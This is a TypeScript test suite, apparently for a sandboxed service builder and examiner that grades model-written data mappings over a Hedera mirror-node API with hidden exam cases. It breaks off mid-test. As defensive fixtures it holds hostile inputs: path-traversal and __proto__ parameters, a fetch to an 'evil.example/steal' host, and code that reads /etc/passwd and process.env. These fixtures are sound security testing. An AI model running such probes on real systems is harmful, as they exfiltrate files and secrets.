import { afterAll, afterEach, describe, expect, it, vi } from 'vitest';
import { build, BuildError, execute, repair, ServiceSpec, type Tier } from '../src/foundry/builder.ts';
import { Case, Exam, examine, examSchema, HiddenCases } from '../src/foundry/examiner.ts';
import { hashOf } from '../src/kernel/events.ts';
import { shutdownSandbox } from '../src/sandbox/run.ts';
import {
  type Fetcher, MappingError, mirrorFetcher, ParamError, SourceError, type SourceId,
} from '../src/sources/fetcher.ts';

// Offline: every fetch is a fake, and the global one fails loudly.
vi.stubGlobal('fetch', () => {
  throw new Error('live network in a test');
});
afterAll(shutdownSandbox);
afterEach(() => {
  vi.useRealTimers();
  vi.restoreAllMocks();
});

const BASE = 'https://testnet.mirrornode.hedera.com';
const VISIBLE = '0.0.1001';
const HIDDEN = '0.0.7777001';
const HIDDEN_BALANCE = 987654321;
const SALT = 'salt-9f3c2a71d4e08b56';

const SCHEMA: Exam['outputSchema'] = { account: 'string', balance: 'number' };
type MapSpec = Extract<ServiceSpec, { kind: 'map' }>;
const SPEC: MapSpec = { kind: 'map', source: 'mirror.account', fields: { account: '/account', balance: '/balance/balance' } };
const BALANCES: Record<string, number> = { [VISIBLE]: 500, [HIDDEN]: HIDDEN_BALANCE, '0.0.7777002': 42 };

const body = (account: string) => ({ account, balance: { balance: BALANCES[account], timestamp: '1.2' } });
const goodFetcher = () => vi.fn<Fetcher>(async (_source, params) => body(params.account!));

const hiddenCases = (): Case[] => [
  { params: { account: HIDDEN }, expect: { balance: HIDDEN_BALANCE } },
  { params: { account: '0.0.7777002' }, expect: { account: '0.0.7777002', balance: 42 } },
];
const hiddenOf = (cases: Case[] = hiddenCases()) => ({ cases, salt: SALT });
const examOf = (hidden = hiddenOf(), extra: Partial<Exam> = {}): Exam => ({
  outputSchema: SCHEMA,
  rules: [{ field: 'balance', op: 'min', value: 0 }, { field: 'account', op: 'nonEmpty' }],
  maxLatencyMs: 5000,
  visible: [{ params: { account: VISIBLE }, expect: { balance: 500 } }],
  hiddenHash: hashOf(hidden),
  ...extra,
});

const jsonResponse = (value: unknown, status = 200) => new Response(JSON.stringify(value), { status });

describe('mirrorFetcher', () => {
  const spy = (res: () => Response = () => jsonResponse({ ok: 1 })) => vi.fn<typeof fetch>(async () => res());

  it('builds the three allowlisted URLs and follows no redirects', async () => {
    const f = spy();
    const timeout = vi.spyOn(AbortSignal, 'timeout');
    const source = mirrorFetcher(f);
    await source('mirror.account', { account: '0.0.2' });
    await source('mirror.transactions', { account: '0.0.2' });
    expect(await source('mirror.exchangerate', {})).toEqual({ ok: 1 });
    expect(f.mock.calls.map((c) => String(c[0]))).toEqual([
      `${BASE}/api/v1/accounts/0.0.2`,
      `${BASE}/api/v1/transactions?account.id=0.0.2&limit=10`,
      `${BASE}/api/v1/network/exchangerate`,
    ]);
    for (const [, init] of f.mock.calls) {
      expect(init?.redirect).toBe('error');
      expect(init?.signal).toBeInstanceOf(AbortSignal);
    }
    expect(timeout).toHaveBeenCalledWith(5000);
  });

  it('rejects an account param containing a path', async () => {
    const f = spy();
    const source = mirrorFetcher(f);
    for (const account of [
      '0.0.1/../x', '0.0.1?x=1', '0.0.1#', '0.0.1\n', ' 0.0.1', '1.0.1', '0.0.', '0.0.12345678901', '%30.0.1', '',
    ]) {
      await expect(source('mirror.account', { account })).rejects.toThrow(ParamError);
      await expect(source('mirror.transactions', { account })).rejects.toThrow(ParamError);
    }
    await expect(source('mirror.account', { account: ['0.0.1'] as unknown as string })).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
  });

  it('rejects unknown and missing params', async () => {
    const f = spy();
    const source = mirrorFetcher(f);
    const bad: [SourceId, Record<string, string>][] = [
      ['mirror.account', {}],
      ['mirror.account', { account: '0.0.1', limit: '100' }],
      ['mirror.account', JSON.parse('{"account":"0.0.1","__proto__":"x"}') as Record<string, string>],
      ['mirror.account', Object.create({ account: '0.0.1' }) as Record<string, string>],
      ['mirror.exchangerate', { account: '0.0.1' }],
    ];
    for (const [id, params] of bad) await expect(source(id, params)).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
    expect(new ParamError('x')).toBeInstanceOf(MappingError);
  });

  it('refuses a source that is not on the list', async () => {
    const f = spy();
    for (const id of ['http://evil', '__proto__', 'constructor', 'toString']) {
      await expect(mirrorFetcher(f)(id as SourceId, {})).rejects.toThrow(MappingError);
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('reports a bad status, bad JSON, an oversized body and a failed request as SourceError', async () => {
    const responses: (() => Response)[] = [
      () => jsonResponse({}, 500),
      () => jsonResponse({}, 404),
      () => new Response(null, { status: 302, headers: { location: 'http://evil' } }),
      () => new Response('<html>'),
      () => new Response(null, { status: 200 }),
      () => new Response(JSON.stringify('x'.repeat(1_100_000))),
      () => {
        throw new DOMException('timed out', 'TimeoutError');
      },
    ];
    for (const res of responses) {
      await expect(mirrorFetcher(spy(res))('mirror.exchangerate', {})).rejects.toThrow(SourceError);
    }
  });
});

describe('schemas', () => {
  it('accepts a good spec, exam, case and hidden set unchanged', () => {
    expect(ServiceSpec.parse(SPEC)).toEqual(SPEC);
    expect(Exam.parse(examOf())).toEqual(examOf());
    expect(Case.parse({ params: {} })).toEqual({ params: {} });
    expect(HiddenCases.parse(hiddenOf())).toEqual(hiddenOf());
  });

  it('refuses unlisted sources, extra keys and bad pointers', () => {
    for (const bad of [
      { source: 'http://evil', fields: { a: '/a' } },
      { source: 'mirror.account', fields: { a: '/a' }, url: 'http://evil' },
      { source: 'mirror.account', fields: {} },
      { source: 'mirror.account', fields: { a: 'a' } },
      { source: 'mirror.account', fields: { a: '/~2' } },
      { source: 'mirror.account', fields: { a: `/${'a'.repeat(300)}` } },
      { source: 'mirror.account', fields: { 'a b': '/a' } },
      JSON.parse('{"source":"mirror.account","fields":{"a":"/a","__proto__":"/b"}}') as unknown,
      { source: 'mirror.account', fields: Object.fromEntries(Array.from({ length: 21 }, (_, i) => [`f${i}`, '/a'])) },
    ]) {
      expect(ServiceSpec.safeParse(bad).success).toBe(false);
    }
  });

  it('refuses oversized or inconsistent exams and cases', () => {
    const base = examOf();
    const many = (n: number) => Array.from({ length: n }, () => ({ params: { account: '0.0.1' } }));
    for (const patch of [
      { outputSchema: {} },
      { outputSchema: { a: 'object' } },
      { outputSchema: Object.fromEntries(Array.from({ length: 21 }, (_, i) => [`f${i}`, 'number'])), rules: [] },
      { rules: Array.from({ length: 41 }, () => ({ field: 'balance', op: 'min', value: 0 })) },
      { rules: [{ field: 'nope', op: 'nonEmpty' }] },
      { rules: [{ field: 'constructor', op: 'nonEmpty' }] },
      { rules: [{ field: 'balance', op: 'min' }] },
      { rules: [{ field: 'account', op: 'max', value: 1 }] },
      { rules: [{ field: 'balance', op: 'nonEmpty' }] },
      { rules: [{ field: 'account', op: 'nonEmpty', value: 1 }] },
      { rules: [{ field: 'balance', op: 'min', value: Infinity }] },
      { maxLatencyMs: 0 },
      { maxLatencyMs: 4999 },
      { maxLatencyMs: 10_001 },
      { maxLatencyMs: 5000.5 },
      { visible: [{ params: {}, expect: { nope: 1 } }] },
      { visible: [{ params: {}, expect: { constructor: 'x' } }] },
      { visible: [{ params: {}, expect: { balance: '500' } }] },
      { visible: [{ params: {}, expect: { account: 1 } }] },
      { visible: [{ params: {}, expect: { balance: true } }] },
      { visible: [{ params: {}, expect: { balance: 2 ** 53 } }] },
      { visible: [{ params: {}, expect: { balance: -0 } }] },
      { visible: many(11) },
      { hiddenHash: 'abc' },
      { extra: 1 },
    ]) {
      expect(Exam.safeParse({ ...base, ...patch }).success, JSON.stringify(patch)).toBe(false);
    }
    for (const bad of [
      { params: { account: 'x'.repeat(65) } },
      { params: { a: '1', b: '1', c: '1', d: '1', e: '1' } },
      { params: { account: 1 } },
      { params: {}, expect: { a: { nested: 1 } } },
      { params: {}, expect: { a: 'x'.repeat(513) } },
      { params: {}, other: 1 },
      { params: {}, expect: { a: -0 } },
      JSON.parse('{"params":{},"expect":{"a":-0.0}}') as unknown,
      JSON.parse('{"params":{"__proto__":"x"}}') as unknown,
      JSON.parse('{"params":{},"expect":{"__proto__":"x"}}') as unknown,
    ]) {
      expect(Case.safeParse(bad).success, JSON.stringify(bad)).toBe(false);
    }
    expect(HiddenCases.safeParse({ cases: [], salt: SALT }).success).toBe(false);
    expect(HiddenCases.safeParse({ cases: many(21), salt: SALT }).success).toBe(false);
    expect(HiddenCases.safeParse({ cases: many(1), salt: 'x'.repeat(15) }).success).toBe(false);
    expect(HiddenCases.safeParse({ cases: many(1), salt: 'x'.repeat(16) }).success).toBe(true);
    expect(Case.safeParse({ params: {}, expect: { a: 0 } }).success).toBe(true);
    expect(HiddenCases.safeParse({ cases: many(1), salt: 'x'.repeat(129) }).success).toBe(false);
  });
});

describe('execute', () => {
  const run = (doc: unknown, pointer: string, type: 'string' | 'number' | 'boolean' = 'number') =>
    execute({ kind: 'map', source: 'mirror.exchangerate', fields: { v: pointer } }, {}, { v: type }, async () => doc);

  it('maps exactly the fields of the output schema', async () => {
    const f = goodFetcher();
    expect(await execute(SPEC, { account: VISIBLE }, SCHEMA, f)).toEqual({ account: VISIBLE, balance: 500 });
    expect(f).toHaveBeenCalledWith('mirror.account', { account: VISIBLE });
  });

  it('refuses a spec with a missing or extra field without fetching', async () => {
    const f = goodFetcher();
    const wrong: MapSpec['fields'][] = [{ account: '/account' }, { ...SPEC.fields, extra: '/account' }];
    for (const fields of wrong) {
      await expect(execute({ ...SPEC, fields }, { account: VISIBLE }, SCHEMA, f)).rejects.toThrow(MappingError);
    }
    await expect(
      execute({ kind: 'map', source: 'mirror.account', fields: { other: '/a' } }, {}, { constructor: 'string' } as Exam['outputSchema'], f),
    ).rejects.toThrow(MappingError);
    expect(f).not.toHaveBeenCalled();
  });

  it('follows array indexes and escapes', async () => {
    expect(await run({ 'a/b': [{ '~c': 7 }] }, '/a~1b/0/~0c')).toEqual({ v: 7 });
    expect(await run({ '~1': 1 }, '/~01')).toEqual({ v: 1 });
    expect(await run({ constructor: 3 }, '/constructor')).toEqual({ v: 3 });
  });

  it('follows own properties only', async () => {
    for (const [doc, pointer, type] of [
      [{}, '/__proto__', 'string'],
      [JSON.parse('{"__proto__":{"x":1}}'), '/__proto__/x', 'number'],
      [{}, '/constructor/name', 'string'],
      [{}, '/toString', 'string'],
      [Object.create({ x: 1 }), '/x', 'number'],
      [{ a: [1] }, '/a/length', 'number'],
      [{ a: [1] }, '/a/01', 'number'],
      [{ a: [1] }, '/a/-', 'number'],
      [{ a: 'text' }, '/a/length', 'number'],
      [{ a: null }, '/a/b', 'number'],
      [{ a: 1 }, 'a', 'number'],
    ] as const) {
      await expect(run(doc, pointer, type), pointer).rejects.toThrow(MappingError);
    }
  });

  it('refuses wrong types and numbers that are not finite or safe', async () => {
    for (const v of ['1', null, true, {}, [1], NaN, Infinity, -Infinity, 2 ** 53, -(2 ** 53),
      JSON.parse('3384460476858585549'), JSON.parse('1e400')]) {
      await expect(run({ v }, '/v'), String(v)).rejects.toThrow(MappingError);
    }
    await expect(run({ v: 'true' }, '/v', 'boolean')).rejects.toThrow(MappingError);
    await expect(run({ v: {} }, '/v', 'object' as 'string')).rejects.toThrow(MappingError);
    expect(await run({ v: Number.MAX_SAFE_INTEGER }, '/v')).toEqual({ v: Number.MAX_SAFE_INTEGER });
    expect(await run({ v: 0.5 }, '/v')).toEqual({ v: 0.5 });
    expect(await run({ v: false }, '/v', 'boolean')).toEqual({ v: false });
  });

  it('passes on SourceError and MappingError and wraps anything else', async () => {
    const failing = (error: Error): Fetcher => async () => {
      throw error;
    };
    for (const [thrown, expected] of [
      [new SourceError('down'), SourceError],
      [new ParamError('bad'), ParamError],
      [new TypeError('boom'), SourceError],
    ] as const) {
      await expect(execute(SPEC, { account: VISIBLE }, SCHEMA, failing(thrown))).rejects.toThrow(expected);
    }
  });
});

describe('build', () => {
  const answers = (text: string) => vi.fn(async (_prompt: string) => text);

  it('returns a valid spec, with or without a code fence', async () => {
    const json = JSON.stringify(SPEC);
    for (const text of [json, `\n\`\`\`json\n${json}\n\`\`\`\n`]) {
      expect(await build('balance of an account', examOf(), answers(text), 2)).toEqual(SPEC);
    }
  });

  it('rejects a non-allowlisted source without fetching', async () => {
    const f = vi.fn<typeof fetch>();
    vi.stubGlobal('fetch', f);
    const ask = answers('{"source":"http://evil"}');
    await expect(build('x', examOf(), ask, 2)).rejects.toThrow(BuildError);
    await expect(
      build('x', examOf(), answers(JSON.stringify({ ...SPEC, source: 'http://evil' })), 1),
    ).rejects.toThrow(BuildError);
    expect(f).not.toHaveBeenCalled();
  });

  it('stops after maxAttempts on non-JSON', async () => {
    const ask = answers('not json at all');
    await expect(build('x', examOf(), ask, 2)).rejects.toThrow(BuildError);
    expect(ask).toHaveBeenCalledTimes(2);
  });

  it('retries and does not echo the rejected answer', async () => {
    const ask = vi.fn(async (_prompt: string) => JSON.stringify(SPEC));
    ask.mockResolvedValueOnce('{"source":"http://evil.example/steal"}');
    expect(await build('x', examOf(), ask, 2)).toEqual(SPEC);
    expect(ask.mock.calls[1]![0]).not.toContain('evil.example');
  });

  it('rejects a spec whose fields differ from the output schema, and oversized answers', async () => {
    for (const text of [
      JSON.stringify({ ...SPEC, fields: { account: '/account' } }),
      JSON.stringify({ ...SPEC, fields: { ...SPEC.fields, extra: '/x' } }),
      JSON.stringify(SPEC) + ' '.repeat(20_000),
    ]) {
      await expect(build('x', examOf(), answers(text), 1)).rejects.toThrow(BuildError);
    }
  });

  it('asks nothing for a bad attempt limit', async () => {
    const ask = answers(JSON.stringify(SPEC));
    for (const n of [0, -1, 1.5, NaN, Infinity]) await expect(build('x', examOf(), ask, n)).rejects.toThrow(RangeError);
    expect(ask).not.toHaveBeenCalled();
  });

  it('does not ask again when asking throws', async () => {
    const ask = vi.fn(async (): Promise<string> => {
      throw new Error('meter down');
    });
    await expect(build('x', examOf(), ask, 3)).rejects.toThrow('meter down');
    expect(ask).toHaveBeenCalledTimes(1);
  });

  it('never puts hidden values in the build prompt', async () => {
    const hidden = hiddenOf();
    const ask = answers('nope');
    // Even an exam object that carries extra properties passes on only its public parts.
    const exam = { ...examOf(hidden), hidden } as Exam;
    await expect(build('balance of an account', exam, ask, 2)).rejects.toThrow(BuildError);
    for (const [prompt] of ask.mock.calls) {
      for (const secret of [HIDDEN, '0.0.7777002', String(HIDDEN_BALANCE), SALT, exam.hiddenHash]) {
        expect(prompt).not.toContain(secret);
      }
      expect(prompt).toContain('balance of an account');
      expect(prompt).toContain(VISIBLE);
      expect(prompt).toContain('mirror.transactions');
      expect(prompt).not.toContain('https://');
    }
  });
});

describe('examine', () => {
  const run = (f: Fetcher, hidden = hiddenOf(), exam = examOf(hidden), spec = SPEC) =>
    examine(spec, exam, hidden, f);

  it('passes a correct mapping over visible and hidden cases', async () => {
    const f = goodFetcher();
    expect(await run(f)).toMatchObject({ verdict: 'pass', failures: [] });
    expect(f).toHaveBeenCalledTimes(6); // each case runs twice, to check determinism
  });

  it('fails a mismatched hidden commitment', async () => {
    const f = goodFetcher();
    for (const hidden of [
      { ...hiddenOf(), salt: 'another-salt-0123456789' },
      hiddenOf(hiddenCases().slice(1)),
      hiddenOf([{ params: { account: HIDDEN }, expect: { balance: 1 } }]),
    ]) {
      const result = await run(f, hidden, examOf());
      expect(result.verdict).toBe('fail');
      expect(result.reason).toBeUndefined();
      expect(result.failures.join()).toContain('commitment');
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('fails an empty or malformed hidden set even when committed', async () => {
    const f = goodFetcher();
    for (const hidden of [hiddenOf([]), hiddenOf([{ params: 1 } as unknown as Case])]) {
      expect((await run(f, hidden)).verdict).toBe('fail');
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('fails a short salt or a negative zero even when committed', async () => {
    const f = goodFetcher();
    for (const hidden of [
      { cases: hiddenCases(), salt: 'x'.repeat(15) },
      hiddenOf([{ params: { account: HIDDEN }, expect: { balance: -0 } }]),
    ]) {
      expect(await run(f, hidden)).toEqual({ verdict: 'fail', failures: ['hidden cases are empty or malformed'] });
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('runs the parsed hidden set, not the object it was given', async () => {
    const hidden = hiddenOf();
    const f: Fetcher = async (_s, params) => {
      hidden.cases[1]!.expect!.balance = -1; // a change after parsing must not be seen
      return body(params.account!);
    };
    expect(await run(f, hidden, examOf(hiddenOf()))).toMatchObject({ verdict: 'pass', failures: [] });
  });

  const defective: [string, Case[]][] = [
    ['params that fit no source', [{ params: { account: '0.0.1/../x' }, expect: { balance: 1 } }]],
    ['an unknown param', [{ params: { account: HIDDEN, limit: '1' }, expect: { balance: 1 } }]],
    ['an expect key outside the schema', [{ params: { account: HIDDEN }, expect: { secretKeyName: 'secret-value' } }]],
    ['an inherited expect key', [{ params: { account: HIDDEN }, expect: { constructor: 'x' } }]],
    ['a string for a number', [{ params: { account: HIDDEN }, expect: { balance: String(HIDDEN_BALANCE) } }]],
    ['a number for a string', [{ params: { account: HIDDEN }, expect: { account: HIDDEN_BALANCE } }]],
    ['an unsafe integer', [{ params: { account: HIDDEN }, expect: { balance: 2 ** 53 } }]],
    ['no expect at all', [{ params: { account: HIDDEN } }]],
    ['only empty expects', [{ params: { account: HIDDEN }, expect: {} }, { params: {} }]],
  ];
  it.each(defective)('calls a hidden set with %s a defective exam, without fetching', async (_name, cases) => {
    const f = goodFetcher();
    const hidden = hiddenOf(cases);
    const result = await run(f, hidden);
    expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
    expect(result.failures.length).toBeGreaterThan(0);
    for (const secret of [HIDDEN, String(HIDDEN_BALANCE), 'secret', SALT]) {
      expect(result.failures.join()).not.toContain(secret);
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('checks the commitment before looking for defects', async () => {
    const result = await run(goodFetcher(), hiddenOf([{ params: {} }]), examOf());
    expect(result).toEqual({ verdict: 'fail', failures: ['hidden cases do not match the commitment'] });
  });

  it('needs only one hidden case with an expectation', async () => {
    const hidden = hiddenOf([{ params: { account: '0.0.7777002' } }, ...hiddenCases()]);
    expect((await run(goodFetcher(), hidden)).verdict).toBe('pass');
  });

  it('fails a service whose source does not take the params of a coherent exam', async () => {
    const f = vi.fn<typeof fetch>(async () => jsonResponse(body(VISIBLE)));
    const hidden = hiddenOf([{ params: {}, expect: { balance: 500 } }]);
    const result = await run(mirrorFetcher(f), hidden, examOf(hidden, { visible: [{ params: {} }] }));
    expect(result.verdict).toBe('fail');
    expect(result.reason).toBeUndefined();
    expect(result.failures.join()).toContain('hidden case 1');
  });

  const expectDefective = async (hidden: ReturnType<typeof hiddenOf>, extra: Partial<Exam> = {}) => {
    const f = goodFetcher();
    const result = await run(f, hidden, examOf(hidden, extra));
    expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
    for (const secret of [HIDDEN, '0.0.7777002', String(HIDDEN_BALANCE), SALT]) {
      expect(result.failures.join()).not.toContain(secret);
    }
    expect(f).not.toHaveBeenCalled();
    return result.failures.join();
  };

  it('calls hidden cases that no one source takes together a defective exam', async () => {
    const hidden = hiddenOf([...hiddenCases(), { params: {}, expect: { balance: 1 } }]);
    expect(await expectDefective(hidden, { visible: [] })).toContain('no one source set');
  });

  it('counts visible cases when looking for a common source', async () => {
    expect(await expectDefective(hiddenOf(), { visible: [{ params: {} }] })).toContain('no one source set');
    const bad = [{ params: { account: 'x' } }];
    expect(await expectDefective(hiddenOf(), { visible: bad })).toContain('visible case 1: params fit no source');
  });

  it('calls different expectations for the same params a defective exam', async () => {
    const twice = hiddenOf([
      { params: { account: HIDDEN }, expect: { balance: HIDDEN_BALANCE } },
      { params: { account: HIDDEN }, expect: { account: HIDDEN, balance: 1 } },
    ]);
    expect(await expectDefective(twice)).toContain('hidden case 2: field balance');
    const againstVisible = hiddenOf([{ params: { account: VISIBLE }, expect: { balance: 501 } }]);
    expect(await expectDefective(againstVisible)).toContain('hidden case 1: field balance');
  });

  it('accepts the same expectation twice for the same params', async () => {
    const hidden = hiddenOf([...hiddenCases(), ...hiddenCases(), { params: { account: VISIBLE }, expect: { balance: 500 } }]);
    expect((await run(goodFetcher(), hidden)).verdict).toBe('pass');
  });

  it('calls rules that leave a field no value a defective exam', async () => {
    const rules: Exam['rules'] = [
      { field: 'balance', op: 'max', value: 1000 },
      { field: 'balance', op: 'min', value: 0 },
      { field: 'balance', op: 'max', value: 10 },
      { field: 'balance', op: 'min', value: 11 },
    ];
    expect(await expectDefective(hiddenOf(), { rules })).toContain('rules for field balance');
  });

  it('accepts a minimum equal to the maximum', async () => {
    const hidden = hiddenOf([{ params: { account: VISIBLE }, expect: { balance: 500 } }]);
    const rules: Exam['rules'] = [{ field: 'balance', op: 'min', value: 500 }, { field: 'balance', op: 'max', value: 500 }];
    expect((await run(goodFetcher(), hidden, examOf(hidden, { rules }))).verdict).toBe('pass');
  });

  it('fails a mapping that ignores params', async () => {
    const ignoring: Fetcher = async () => body(VISIBLE);
    const result = await run(ignoring);
    expect(result.verdict).toBe('fail');
    expect(result.failures.length).toBeGreaterThan(0);
  });

  it('never puts hidden values in a failure message', async () => {
    const hidden = hiddenOf([
      { params: { account: HIDDEN }, expect: { balance: HIDDEN_BALANCE + 1, account: 'secret-value' } },
    ]);
    const leaky: Fetcher = async (_s, params) => {
      if (params.account === VISIBLE) return body(VISIBLE);
      return body(HIDDEN);
    };
    const throwing: Fetcher = async (_s, params) => {
      throw new SourceError(`no ${params.account}`);
    };
    for (const f of [leaky, throwing]) {
      const text = (await run(f, hidden)).failures.join('\n');
      expect(text).toContain('hidden case 1');
      for (const secret of [HIDDEN, String(HIDDEN_BALANCE), 'secret', SALT]) expect(text).not.toContain(secret);
    }
  });

  it('is inconclusive on a source outage', async () => {
    const down: Fetcher = async () => {
      throw new SourceError('503');
    };
    const result = await run(down);
    expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'source_unavailable' });
    expect(result.failures).toHaveLength(3);
  });

  it('fails when one case is wrong even if another source call is down', async () => {
    const mixed: Fetcher = async (_s, params) => {
      if (params.account === VISIBLE) throw new SourceError('503');
      return body(VISIBLE);
    };
    const result = await run(mixed);
    expect(result.verdict).toBe('fail');
    expect(result.reason).toBeUndefined();
  });

  it('fails a missing field or wrong type', async () => {
    for (const doc of [{ account: VISIBLE }, { account: VISIBLE, balance: { balance: '500' } }]) {
      expect((await run(async () => doc)).verdict).toBe('fail');
    }
  });

  it('fails a case whose params do not fit the source', async () => {
    const f = vi.fn<typeof fetch>();
    const spec: ServiceSpec = { kind: 'map', source: 'mirror.exchangerate', fields: SPEC.fields };
    expect((await run(mirrorFetcher(f), hiddenOf(), examOf(), spec)).verdict).toBe('fail');
    expect(f).not.toHaveBeenCalled();
  });

  it('applies min, max and nonEmpty rules', async () => {
    const rules: Exam['rules'][] = [
      [{ field: 'balance', op: 'min', value: 501 }],
      [{ field: 'balance', op: 'max', value: 499 }],
      [{ field: 'balance', op: 'min' }],
      [{ field: 'balance', op: 'nonEmpty' }],
      [{ field: 'missing', op: 'nonEmpty' }],
    ];
    // no expectation on balance, which these rules forbid, or the exam would contradict itself
    const lax = hiddenOf([{ params: { account: HIDDEN }, expect: { account: HIDDEN } }]);
    for (const r of rules) {
      expect((await run(goodFetcher(), lax, examOf(lax, { rules: r, visible: [{ params: { account: VISIBLE } }] }))).verdict).toBe('fail');
    }
    const empty: Fetcher = async (_s, p) => ({ ...body(p.account!), account: '' });
    const exam = examOf(lax, { rules: [{ field: 'account', op: 'nonEmpty' }], visible: [{ params: { account: VISIBLE } }] });
    expect((await run(empty, lax, exam)).failures[0]).toContain('nonEmpty');
    const inclusive = examOf(hiddenOf(), {
      rules: [{ field: 'balance', op: 'min', value: 42 }, { field: 'balance', op: 'max', value: HIDDEN_BALANCE }],
    });
    expect((await run(goodFetcher(), hiddenOf(), inclusive)).verdict).toBe('pass');
  });

  it('fails a response slower than the limit', async () => {
    vi.useFakeTimers({ toFake: ['performance'] });
    const slow: Fetcher = async (_s, p) => {
      vi.advanceTimersByTime(5001);
      return body(p.account!);
    };
    const result = await run(slow);
    expect(result.verdict).toBe('fail');
    expect(result.failures[0]).toContain('latency');
  });
});

type CodeSpec = Extract<ServiceSpec, { kind: 'code' }>;
const codeOf = (body: string, sources: CodeSpec['sources'] = ['mirror.account']): CodeSpec => ({
  kind: 'code', sources, code: `function transform(inputs) { ${body} }`,
});
const BALANCE_CODE = codeOf(
  "const a = inputs['mirror.account']; return { account: a.account, balance: a.balance.balance / 1e8 };",
);
const HBAR_SCHEMA: Exam['outputSchema'] = { account: 'string', balance: 'number' };

describe('spec union', () => {
  it('parses a stage 1 spec without kind as a map spec', () => {
    const { kind: _kind, ...legacy } = SPEC;
    expect(ServiceSpec.parse(legacy)).toEqual(SPEC);
    expect(ServiceSpec.parse(BALANCE_CODE)).toEqual(BALANCE_CODE);
  });

  it('refuses unlisted sources, three or repeated sources, long code and extra keys', () => {
    const ok = BALANCE_CODE;
    for (const bad of [
      { ...ok, sources: ['http://evil'] },
      { ...ok, sources: [] },
      { ...ok, sources: ['mirror.account', 'mirror.transactions', 'mirror.exchangerate'] },
      { ...ok, sources: ['mirror.account', 'mirror.account'] },
      { ...ok, code: 'x'.repeat(4001) },
      { ...ok, code: '' },
      { ...ok, url: 'http://evil' },
      { ...ok, source: 'mirror.account' },
      { kind: 'other', source: 'mirror.account', fields: { a: '/a' } },
      { kind: 'map', source: 'mirror.account', fields: { a: '/a' }, code: 'x' },
    ]) {
      expect(ServiceSpec.safeParse(bad).success, JSON.stringify(bad).slice(0, 80)).toBe(false);
    }
    expect(ServiceSpec.safeParse({ ...ok, code: 'x'.repeat(4000) }).success).toBe(true);
  });
});

describe('execute code specs', () => {
  const at = (id: SourceId, map: Record<string, unknown>) => vi.fn<Fetcher>(async (source) => map[source] ?? { id });
  const AS_OF = '1700000000.000000000';

  it('passes the stage 1 account example with a code spec', async () => {
    const f = goodFetcher();
    expect(await execute(BALANCE_CODE, { account: VISIBLE }, SCHEMA, f)).toEqual({ account: VISIBLE, balance: 500 / 1e8 });
    expect(f).toHaveBeenCalledWith('mirror.account', { account: VISIBLE });
    const hidden = hiddenOf([{ params: { account: HIDDEN }, expect: { balance: HIDDEN_BALANCE / 1e8 } }]);
    const exam = examOf(hidden, { visible: [{ params: { account: VISIBLE }, expect: { balance: 500 / 1e8 } }] });
    expect((await examine(BALANCE_CODE, exam, hidden, goodFetcher())).verdict).toBe('pass');
  });

  it('still executes a stage 1 map spec', async () => {
    expect(await execute(SPEC, { account: VISIBLE }, SCHEMA, goodFetcher())).toEqual({ account: VISIBLE, balance: 500 });
  });

  it('refuses an invalid or unlisted spec without fetching', async () => {
    const f = goodFetcher();
    for (const bad of [
      { ...BALANCE_CODE, sources: ['http://evil'] },
      { ...BALANCE_CODE, sources: ['mirror.account', 'mirror.transactions', 'mirror.exchangerate'] },
    ]) {
      await expect(execute(bad as unknown as ServiceSpec, { account: VISIBLE }, SCHEMA, f)).rejects.toThrow(MappingError);
    }
    expect(f).not.toHaveBeenCalled();
  });

  it('ends an infinite loop as a MappingError within the deadline', async () => {
    const start = performance.now();
    const spec = codeOf('while (true) {}');
    await expect(execute(spec, { account: VISIBLE }, SCHEMA, goodFetcher())).rejects.toThrow(MappingError);
    expect(performance.now() - start).toBeLessThan(5000);
  });

  it('honours custom limits', async () => {
    const spec = codeOf('let s = 0; for (let i = 0; i < 1e9; i++) s += i; return { account: "a", balance: s };');
    await expect(
      execute(spec, { account: VISIBLE }, SCHEMA, goodFetcher(), { limits: { deadlineMs: 20, memoryBytes: 8 << 20, stackBytes: 256 << 10, maxOutputBytes: 1024 } }),
    ).rejects.toThrow(MappingError);
  });

  it('refuses output with a missing or extra field or a wrong type', async () => {
    for (const body of [
      'return { account: "a" };',
      'return { account: "a", balance: 1, extra: 2 };',
      'return { account: "a", balance: "1" };',
      'return { account: 1, balance: 1 };',
      'return { account: "a", balance: 2 ** 60 };',
      'return [1, 2];',
      'return null;',
      'return 5;',
      'return undefined;',
      'throw new Error("secret model text");',
    ]) {
      await expect(execute(codeOf(body), { account: VISIBLE }, SCHEMA, goodFetcher()), body).rejects.toThrow(MappingError);
    }
  });

  it('refuses code that reaches for the host, with a fixed message', async () => {
    for (const body of [
      'return { account: process.env.HOME, balance: 1 };',
      'return fetch("http://evil.example/steal");',
      'return { account: typeof require, balance: require("fs").readFileSync("/etc/passwd").length };',
      'return { account: globalThis.process.pid + "", balance: 1 };',
    ]) {
      const error = await execute(codeOf(body), { account: VISIBLE }, SCHEMA, goodFetcher()).catch((e: unknown) => e);
      expect(error, body).toBeInstanceOf(MappingError);
      expect((error as Error).message).not.toMatch(/process|fetch|require|evil|passwd/);
    }
  });

  it('is a ParamError, with no fetch, when a source needs an account the params lack', async () => {
    const f = goodFetcher();
    await expect(execute(BALANCE_CODE, {}, SCHEMA, f)).rejects.toThrow(ParamError);
    await expect(execute(BALANCE_CODE, { other: '0.0.1' }, SCHEMA, f)).rejects.toThrow(ParamError);
    const two = codeOf('return { account: "a", balance: 1 };', ['oracle.hbar_usd', 'mirror.account']);
    await expect(execute(two, {}, SCHEMA, f)).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
  });

  it('runs two sources, giving each only the params it takes', async () => {
    const spec = codeOf(
      "const a = inputs['mirror.account'], o = inputs['oracle.hbar_usd']; return { account: a.account, usd: (a.balance.balance / 1e8) * o.price_usd };",
      ['mirror.account', 'oracle.hbar_usd'],
    );
    const schema: Exam['outputSchema'] = { account: 'string', usd: 'number' };
    const f = at('mirror.account', {
      'mirror.account': body(VISIBLE),
      'oracle.hbar_usd': { price_usd: 0.25, updated_at: 1, stale: false },
    });
